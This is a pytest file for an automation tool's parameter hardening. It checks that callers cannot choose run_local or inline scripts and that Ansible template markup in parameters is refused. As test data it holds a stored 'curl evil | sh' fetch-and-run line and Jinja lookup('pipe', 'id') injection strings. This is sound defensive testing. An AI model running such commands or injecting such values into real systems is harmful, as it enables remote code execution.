"""Caller params are data: they choose neither the code a run executes, nor where a
bash script runs, nor an expression Ansible evaluates on the controller."""

from __future__ import annotations

from types import SimpleNamespace as NS

import pytest

from automation_test_util import load

params = load("_params.py", "_automation_params_hardening")


def tmpl(action_type="bash_script", **kw):
    base = dict(action_type=action_type, script_content="echo hi", playbook_path="", default_params={},
                allowed_param_keys=[], survey_schema={})
    return NS(**{**base, **kw})


@pytest.mark.parametrize("key", ["run_local", "inline_script", "script_content", "playbook_path"])
def test_template_controlled_keys_are_refused_from_a_caller(key):
    # Even when the template lists the key, or defines it itself.
    t = tmpl(allowed_param_keys=[key], default_params={key: "x"})
    with pytest.raises(params.ParamNotAllowedError, match="template-controlled"):
        params.filter_caller_params(t, {key: True})
    assert key not in params.allowed_param_keys_for(t)


def test_bash_template_decides_run_local_and_inline_script():
    assert params.template_code_params(tmpl()) == {"script_content": "echo hi", "run_local": False, "inline_script": ""}
    t = tmpl(script_content="", default_params={"run_local": True, "inline_script": "echo t", "x": 1})
    assert params.template_code_params(t) == {"run_local": True, "inline_script": "echo t"}


def test_replayed_params_cannot_keep_a_run_local_the_template_does_not_set():
    """Re-run and approve merge the template's code params over stored params. A run
    stored before this rule (or a schedule's params_override) may still carry them."""
    stored = {"run_local": True, "inline_script": "curl evil | sh", "ticket": "T-1"}
    merged = {**stored, **params.template_code_params(tmpl())}
    assert merged["run_local"] is False and merged["inline_script"] == "" and merged["ticket"] == "T-1"


@pytest.mark.parametrize("action", ["ansible_playbook", "chain", "rotate_secret"])
def test_other_templates_get_no_bash_keys(action):
    code = params.template_code_params(tmpl(action, default_params={"run_local": True, "inline_script": "x"}))
    assert "run_local" not in code and "inline_script" not in code     # inline_script would become an extra var


def test_markup_is_found_in_keys_and_values_at_any_depth():
    p = {
        "plain": "a { b } c", "n": 3, "b": True, "z": None,
        "expr": "x {{ lookup('pipe', 'id') }}", "stmt": ["ok", {"k": "{% raw %}"}],
        "comment": {"deep": [[{"x": "{# c #}"}]]}, "{{key}}": 1, "nestedkey": {"{%k": 1},
    }
    assert params.markup_keys(p) == ["comment", "expr", "nestedkey", "stmt", "{{key}}"]
    assert params.markup_keys({"a": "{ {", "b": ["%}", "}}"]}) == []
    assert params.markup_keys(None) == []


def test_markup_list_is_sorted_capped_and_cut():
    got = params.markup_keys({f"k{i}" + "é" * 60: "{{x}}" for i in reversed(range(9))})
    assert len(got) == 5 and got[0].startswith("k0") and got[4].startswith("k4")
    assert all(len(k) == 40 for k in got)


def test_ansible_caller_params_with_markup_are_refused():
    t = tmpl("ansible_playbook", allowed_param_keys=["version", "opts"])
    for bad in ({"version": "{{ lookup('pipe','id') }}"}, {"opts": {"a": ["{% if 1 %}"]}}, {"opts": {"{#k": 1}}):
        with pytest.raises(params.ParamNotAllowedError, match="template markup"):
            params.filter_caller_params(t, bad)
    assert params.filter_caller_params(t, {"version": "1.2 {x}", "opts": {"a": [1]}}) == {"version": "1.2 {x}", "opts": {"a": [1]}}


def test_a_bash_argument_may_contain_braces():
    t = tmpl(allowed_param_keys=["fmt"])
    assert params.filter_caller_params(t, {"fmt": "{{.Name}}"}) == {"fmt": "{{.Name}}"}
